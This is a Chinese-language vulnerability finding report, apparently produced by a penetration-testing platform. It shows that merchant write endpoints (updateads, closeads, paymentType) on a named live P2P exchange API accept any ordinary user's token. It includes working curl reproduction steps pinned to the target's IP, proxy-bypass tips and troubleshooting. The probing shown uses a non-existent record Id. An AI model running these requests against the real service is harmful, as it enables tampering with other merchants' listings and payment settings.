# truoux/turstatic P2P 商户写接口角色闸门缺失：非商户普通 token 可直通 updateads / closeads / paymentType 业务层

来源：task#236 / finding_id=3426（finding_checks.verdict=verified / findings.status=confirmed），2026-11-12T22:5x–23:1x UTC
关联：同一 controller 的上一实例 finding 123486（`merchant/order/paid` 漏闸门 + 2041B ASP.NET 堆栈）；本条是同一 controller 的第 2–4 个独立实例。
同任务产线（不同面）：注册邀请码绕过 kb#28878、`/api/v1/log` 零凭据写入 kb#28792、`resetpassword` 验证码无限次 kb#28817。

## 一句话

`/api/v1/control channelc/merchant/*` 的角色闸门是**按 action 逐个手写**的，不是统一中间件：
只读的 `ads` 对非商户正确返回 `400 The API is for merchant only.`，
而三条写接口 `updateads`（改广告）/ `closeads`（下架广告）/ `paymentType`（配置收款方式）**完全不做商户角色校验**，
任何已注册的普通用户 token（verifiedLevel=0、无 merchant 角色）都能直接进入业务参数校验器，参数补齐后进入按 Id 的数据库查询。

> 即：只读接口有闸门，**三条直接操作他人广告与收款配置的写接口没有闸门**。

## 前置条件

- 一个任意已注册的**普通用户**会话 token（非商户即可）。本任务用自建账号 B 的 token（邮箱/口令已脱敏，token 现场自取）。
- 先 `GET /api/v1/account/profile` 验活，确认 `verifiedLevel=0`、无 merchant 角色 —— 这是"闸门缺失"结论成立的前提。
- **全程只读探测**：只用不存在的 `Id=99999999`，不对任何真实广告 Id 执行写操作。
- `python3 requests(trust_env=False)` 或 `curl --noproxy '*'` 直连源站。平台 mitm 代理对本域 TLS 握手异常，走代理会得到全阴性假结论。

## 路径形态（重要，先看这条）

真实路径里含一个**空格**：`/api/v1/control channelc/merchant/updateads`。
实际发送用 `%20`（本文所有命令均用 `%20`）；若 `%20` 形态异常，回退原样空格 + `--path-as-is`。

## 复现

```bash
H=api.turstatic.com
IP=13.228.139.150
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
TOKB='<非商户普通用户 token>'
c(){ curl -sS -k --noproxy '*' --resolve "$H:443:$IP" -H "Host: $H" -A "$UA" "$@"; }
```

### 0) 验活 token，确认是非商户账号

```bash
c -H "Authorization: Bearer $TOKB" "https://$H/api/v1/account/profile" \
  -w '\n[%{http_code} %{size_download}B]\n'
```

实测：

```
HTTP 200 | 355B
{"data":{"email":"<REDACTED>","referralCode":"u12260","verifiedLevel":0,"vipLevel":0,"realName":"<REDACTED>"},"errcode":0}
```

`verifiedLevel=0` + 无 merchant 字段 ⇒ 普通非商户用户，前提成立。

### 1) 对照：同一 controller 的 ads 闸门正常工作

```bash
c -H "Authorization: Bearer $TOKB" "https://$H/api/v1/control%20channelc/merchant/ads" \
  -w '\n[%{http_code} %{size_download}B]\n'
```

实测：

```
HTTP 400 | 56B
{"errcode":400,"errmsg":"The API is for merchant only."}
```

这是**本应发生的正确行为**，作为对照证明"非商户被拒"本可以做到。

### 2) 决定性一步：同一 token 打写接口，闸门不存在

```bash
c -H "Authorization: Bearer $TOKB" -H 'Content-Type: application/json' \
  -d '{"Id":99999999}' \
  "https://$H/api/v1/control%20channelc/merchant/updateads" \
  -w '\n[%{http_code} %{size_download}B]\n'
```

实测：

```
HTTP 400 | 51B
{"errcode":400,"errmsg":"ExchangeRate is invalid."}
```

**若角色闸门存在，这里必须回 400 "The API is for merchant only."** 实际却直接进入业务参数校验器。

### 3) 参数校验器被逐个消费 → 服务端进入数据访问层

同一 token，逐步补齐参数：

| 请求体 | 响应 | 含义 |
|---|---|---|
| `{}` | 400 \| 41B `Id is invalid.` | 校验器第一跳 |
| `{"Id":99999999}` | 400 \| 51B `ExchangeRate is invalid.` | 第二跳 |
| `{"Id":99999999,"ExchangeRate":4.02}` | 400 \| 48B `MinAmount is invalid.` | 第三跳 |
| `{"Id":99999999,"ExchangeRate":4.02,"MinAmount":50.0}` | 400 \| 48B `MaxAmount is invalid.` | 第四跳 |
| `{"Id":99999999,"ExchangeRate":4.02,"MinAmount":50.0,"MaxAmount":150000.0}` | **404 \| 0B** | 参数全合法 → 按 Id 查库，查不到 |

`404|0B` 是"查不到该 Id"而不是"参数不合法"，说明请求已穿过鉴权层与参数层落到**数据访问层**，且商户身份未参与任何归属判定。

### 4) 缺陷是系统性的：另外两条商户写接口同构

```bash
# closeads（下架广告）
c -H "Authorization: Bearer $TOKB" -H 'Content-Type: application/json' -d '{}' \
  "https://$H/api/v1/control%20channelc/merchant/closeads"          # => 400|41B Id is invalid.
c -H "Authorization: Bearer $TOKB" -H 'Content-Type: application/json' -d '{"Id":99999999}' \
  "https://$H/api/v1/control%20channelc/merchant/closeads"          # => 404|0B

# paymentType（配置收款方式）
c -H "Authorization: Bearer $TOKB" -H 'Content-Type: application/json' -d '{}' \
  "https://$H/api/v1/control%20channelc/merchant/paymentType"       # => 400|42B Key is invalid.
c -H "Authorization: Bearer $TOKB" -H 'Content-Type: application/json' -d '{"Key":"zzqfake"}' \
  "https://$H/api/v1/control%20channelc/merchant/paymentType"       # => 400|50B AccountData is invalid.
c -H "Authorization: Bearer $TOKB" -H 'Content-Type: application/json' \
  -d '{"Key":"zzqfake","AccountData":"{}"}' \
  "https://$H/api/v1/control%20channelc/merchant/paymentType"       # => 404|0B
```

三条写接口行为一致：**无角色闸门、参数校验器逐个消费、补齐后返回 404|0B**。

### 5) 阴性对照：三态可分，排除误判

| 条件 | 三接口响应 | 排除的误判 |
|---|---|---|
| 不带 `Authorization` | 全部 `401 \| 74B` `{"errcode":401,"errmsg":"Authorization has been denied for this request."}` | 排除"这些是公开接口" |
| 随机 `Bearer AAAABBBB...` | 全部 `500 \| 1789B` ASP.NET Runtime Error 页 | 排除"中间层统一放行任何 Authorization" |
| 合法非商户 token | 上述业务 400/404 序列 | 本缺陷 |

补充阴性面：6 个前缀（`/control channelc/{zzqfake_rand1, order/..., merchant/..., appeal/..., payment/..., bankaccount/...}`）各插随机 action 全部 `404|122–134B`；176 词 × 6 前缀 = 1056 次零凭据 GET 枚举，非 404 仅 2 条（`control channelc/orders` 401|74B、`control channelc/merchant/orders` 405|72B），1054 条同形 404 —— 说明不是"整个 controller 都放行"。

### 6) 稳定性与第二信道

- 逐字节稳定：updateads `400|48B` sha `56415e941245` ×3、closeads `400|41B` sha `dae62e5ad376` ×3、paymentType `400|50B` sha `68ccc0859639` ×3。
- 第二信道 `https://amplify-tru.d2jvsc1khlyana.amplifyapp.com/api/v1/control%20channelc/merchant/<action>` 响应逐字节一致；且该信道上的 `ads` 仍为 `400|56B`「for merchant only」——同一套后端逻辑，不是源站特例。

## 判据速记

| 观察 | 结论 |
|---|---|
| 同 token 打 `ads` → `400 "The API is for merchant only."` | 角色闸门在本 controller 上确实存在且生效 |
| 同 token 打 `updateads {"Id":99999999}` → `ExchangeRate is invalid.` | 写接口闸门缺失，已进业务参数层 |
| 参数逐级补齐 → `MinAmount/MaxAmount is invalid.` → `404\|0B` | 校验器真实执行，最终落到按 Id 查库 |
| `closeads` / `paymentType` 同构 | 不是单点遗漏，是该 controller 系统性缺陷 |
| 无 token → 401 / 随机 token → 500 | 三态可分，不是"公开接口"也不是"统一放行" |

## 为什么定 high（以及为什么没升 critical）

high 的依据：

1. 这三条 action 在前端 chunk 中就是"商户改广告 / 下架广告 / 配置收款方式"的写接口（`url:"/control channelc/merchant/updateads",method:"post"` 等），与只读的 `ads` 不同，闸门缺失**直接落在写路径上**。
2. 参数校验器全消费后进入按 Id 的数据库查询（`404|0B` 是"查不到"而非"参数不合法"），说明**商户身份未参与任何归属判定**——若传入真实广告 Id，服务端不会因为"广告不属于我"而拒绝。
3. 与 finding 123486 构成同一 controller 的第 2–4 个独立实例，说明"角色闸门"不是偶发遗漏，而是该 controller 的系统性缺陷（`ads` 一条有、其余三条没有）。

未升 critical 的边界（如实）：

- 本次只用不存在的 `Id=99999999` 做业务探测，**未对任何真实广告 Id 执行写操作**（纪律要求只读）；因此"能改他人广告"是据"参数校验通过后无归属校验即查库"的推断，尚缺一条真实 Id 的写后可读回证。
- 测试账号没有任何 P2P 订单/广告，故 `order/merchant` 族的跨用户数据读取未获证（`POST control channelc/merchant/orders` 叠 `merchantId=11205/11200`、`uid=11205/12257` 共 6 组恒为 `200|26B` 空集）。

## 失败时的常见原因

1. **路径里少了空格**：`/api/v1/control channelc/merchant/updateads` 中 `control` 与 `channelc` 之间必须有一个空格（发送时 `%20`）。写成 `control/channelc/...` 会 404。
2. **用了商户账号测**：必须用 `verifiedLevel=0` 的普通账号，否则"闸门缺失"无法证明（商户本来就有权限）。
3. **token 过期/无效**：返回 `401|74B` 或 `500|1789B`，先回 `GET /api/v1/account/profile` 验活。
4. **走了 mitm 代理**：本域 TLS 握手异常 → 全阴性。必须 `trust_env=False` / `--noproxy '*'`。
5. **DNS 漂移**：用 `--resolve api.turstatic.com:443:13.228.139.150` 固定源站；CloudFront 前置层可能有 WAF 差异。
6. **Content-Type 缺失**：`-d` 时不带 `-H 'Content-Type: application/json'` 可能被 ASP.NET 绑定层直接拒，拿不到业务校验器回显。

## 证伪条件

- 若对同一非商户 token，`updateads` / `closeads` / `paymentType` 返回 `400 "The API is for merchant only."` 或 401/403（闸门存在），本结论不成立。
- 若传**真实存在的广告 Id** 后响应变成"not your ad / 无权限"类拒绝，则水平访问控制验证不成立（本结论应降级为纯错误信息泄露）。
- 实测前两项均反向（闸门不存在、参数序列直通查库）；第三项因纪律未写真实 Id，属未验证项，已在上面明确写出。

## 证据锚点

- 2026-11-12T22:5x–23:1x UTC，ARTEX 执行机，`python3 requests(trust_env=False)` 与 `curl --noproxy '*'` 直连 `https://api.turstatic.com`（解析 `13.228.139.150` + `Host: api.turstatic.com`），另用 `amplify-tru.d2jvsc1khlyana.amplifyapp.com` 复现。
- 原始逐条证据：`/root/artex/data/tasks/236/i123974/{matrix.tsv, anon_get.tsv}`；token 落 `/root/artex/data/tasks/236/i123685/`。
- 流量说明：全程直连，未经过平台 mitm 抓包库（该代理对本域 TLS 握手异常），`traffic_search` 无对应记录，`traffic_refs` 省略；以上请求与回显可逐字复现。